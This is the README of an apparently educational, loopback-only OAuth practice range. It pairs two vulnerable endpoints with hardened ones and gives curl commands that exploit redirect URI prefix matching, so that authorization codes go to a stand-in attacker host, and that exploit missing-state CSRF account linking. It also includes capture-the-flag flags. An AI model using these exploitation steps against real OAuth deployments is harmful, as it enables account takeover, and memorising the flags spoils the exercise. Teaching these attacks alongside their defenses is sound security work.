# Chapter 35 Practice Range: OAuth 2.1 & OpenID Connect

A standalone, loopback-only Go environment reproducing the high-impact flaw classes in OAuth 2.0 implementations: **Redirect URI Tampering** (authorization code exfiltration) and **Missing State CSRF Account Linking**, paired with OAuth 2.1 exact-match allowlisting, PKCE S256 verification, single-use codes, rotating refresh tokens, and cryptographic per-session state.

The range implements a real, if miniature, authorization server:

- `/v0/authorize` and `/v1/authorize` reply with real `302` redirects whose `Location` carries `code` + `state` (the default response; `?format=json` mirrors the same data for the PoC).
- `/v0/token` and `/v1/token` are working token endpoints (`authorization_code` and `refresh_token` grants) that issue bearer access tokens and refresh tokens.
- `/v0/callback` and `/v1/callback` complete the account-linking step.

## Quick Start

```bash
# 1. Start the range server on http://127.0.0.1:8635
go run ./cmd/range

# 2. In another terminal, run the automated exploit proof-of-concept
./run.sh

# 3. Run the Go unit test suite
go test -v .
```

## Challenge Overview

### 1. Redirect URI Tampering → Code Exfiltration (`GET /v0/authorize` vs `GET /v1/authorize`)

- **Vulnerability:** v0 validates the incoming `redirect_uri` with loose prefix matching (`strings.HasPrefix(redirectURI, "https://app.meridian.bank")`). `https://app.meridian.bank.attacker.evil/oauth/callback` passes, and the server responds with a **real `302`** whose `Location` hands the authorization code to the attacker's host. The stolen code is then redeemable at `POST /v0/token`: PKCE is never verified, so no `code_verifier` is needed, and the code stays reusable.
- **Exploitation:**
  ```bash
  # The 302 really ships the code to the attacker host:
  curl -s -i "http://127.0.0.1:8635/v0/authorize?client_id=meridian-mobile-app&response_type=code\
  &redirect_uri=https://app.meridian.bank.evil-attacker.com/oauth/callback&state=xyz987"
  # Location: https://app.meridian.bank.evil-attacker.com/oauth/callback?code=authcode_...&state=xyz987

  # Range diagnostics mirror (flags the exfiltration for the PoC):
  curl -s "http://127.0.0.1:8635/v0/authorize?client_id=meridian-mobile-app&response_type=code\
  &redirect_uri=https://app.meridian.bank.evil-attacker.com/oauth/callback&state=xyz987&format=json"

  # Redeem the stolen code — no verifier, victim tokens returned:
  curl -s -X POST http://127.0.0.1:8635/v0/token \
    -d grant_type=authorization_code -d client_id=meridian-mobile-app \
    -d code=authcode_... -d redirect_uri=https://app.meridian.bank.evil-attacker.com/oauth/callback
  ```
  The diagnostics flag `FLAG{oauth_redirect_tampering_code_theft_7109}` appears only when the redirect host is not `app.meridian.bank`.
- **Defense (`GET /v1/authorize` + `POST /v1/token`):**
  - `redirect_uri` must match the registered URI character-for-character (constant-time compare); prefix and subdomain deviations get `400`.
  - PKCE **S256** is mandatory: the challenge is required at `/v1/authorize` and the verifier is verified at `/v1/token` with SHA-256. A stolen code is useless without the verifier.
  - Codes are **single-use**: replaying one returns `invalid_grant (reuse detected)` and revokes every token minted from that code (the whole token family).
  - The default response is a real `302` with the server-generated `state` echoed in the `Location`.

### 2. Missing State → CSRF Account Linking (`POST /v0/callback` vs `POST /v1/callback`)

- **Vulnerability:** v0 never issues, stores, or verifies any `state` value: every callback is accepted, including one with no `state` at all, and the external OAuth identity is linked to the victim's session. An attacker can therefore make the victim's browser complete the *attacker's* OAuth flow (classic login-CSRF account linking).
- **Exploitation:**
  ```bash
  # No state at all — still linked:
  curl -s -X POST http://127.0.0.1:8635/v0/callback -H 'Content-Type: application/json' \
    -d '{"code":"authcode_sample_123","state":"","attacker_oauth_sub":"evil_user_99"}'
  # A static attacker-chosen state is also accepted unverified:
  curl -s -X POST http://127.0.0.1:8635/v0/callback -H 'Content-Type: application/json' \
    -d '{"code":"authcode_sample_123","state":"static_state_123","attacker_oauth_sub":"evil_user_99"}'
  ```
  Both link the identity and reveal `FLAG{oauth_missing_state_csrf_linking_3821}`.
- **Defense (`GET /v1/authorize` + `POST /v1/callback`):** `/v1/authorize` generates a fresh 128-bit cryptographic `state` per request, sets it in an `HttpOnly` `SameSite=Lax` cookie (`oauth_state`), and echoes it in the redirect. `/v1/callback` compares the presented `state` with the cookie in constant time; a missing cookie, missing value, or mismatch is rejected with `403 csrf_detected`. The state is consumed after one successful callback.
- **Refresh token hygiene (`POST /v1/token`, `refresh_token` grant):** v1 rotates the refresh token on every use and detects reuse: presenting a rotated-out token returns `invalid_grant (reuse detected)` and revokes the entire token family (access + refresh). v0 hands back the same refresh token forever and never notices replays.

### Range diagnostics

- `?format=json` (or `Accept: application/json`) on `/v0/authorize` mirrors what the real `302` sent, including `location`, `code`, and `state`. This exists so the PoC and your tooling can read the redirect without a browser; the default, non-JSON response is the genuine `302`.
- The two flags are verification-gated through `GET /verify?lab=redirect|csrf&flag=...`.
- Everything binds to `127.0.0.1`; no traffic leaves the loopback interface.
